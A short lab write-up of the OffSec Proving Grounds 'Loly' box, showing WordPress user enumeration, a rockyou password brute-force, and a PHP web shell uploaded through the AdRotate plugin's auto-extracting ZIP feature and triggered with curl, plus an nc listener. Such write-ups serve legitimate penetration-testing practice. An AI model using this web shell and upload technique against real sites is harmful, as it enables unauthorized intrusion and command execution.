# OffSec PG: Loly

**OS:** Linux
**Difficulty:** Easy
**Result:** `www-data` shell → user/root (completed manually with AI)

## Recon

- Nmap showed port 80 (nginx) → WordPress site
- `/etc/hosts` entry needed: `192.168.113.121 loly.lc`
- WordPress admin login: `http://loly.lc/wordpress/wp-admin/`

## Foothold

1. Enumerated usernames via `wpscan --enumerate u` → found `loly`
2. Brute-forced password with rockyou → `loly:fernando`
3. Logged into WordPress admin
4. Identified **AdRotate** plugin installed and accessible
5. Theme/plugin upload via MSF `wp_admin_shell_upload` failed (upload endpoint blocked)

## Exploitation - AdRotate ZIP upload

AdRotate allows `.zip` banner uploads and **auto-extracts** into `/var/www/html/wordpress/wp-content/banners/`.

```bash
mkdir shell
echo '<?php system($_GET["cmd"]); ?>' > shell/shell.php
cd shell && zip ../shell.zip shell.php && cd ..
```

Uploaded shell.zip via AdRotate → Manage Media → extracted to:

```text
/wordpress/wp-content/banners/shell.php
```

Start listener:

```bash
rlwrap nc -lvnp 5555
```

Triggered shell:

```bash
curl "http://loly.lc/wordpress/wp-content/banners/shell.php?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Notes
The banner folder exists but directory listing is disabled (403 on /wp-content/banners/) — the shell 404'd until the ZIP was rebuilt flat (no shell/ folder prefix).

searchsploit addrotate typo cost time, real command is adrotate.

Box completed with cloud AI for the rest of the privesc path after credits ran out.
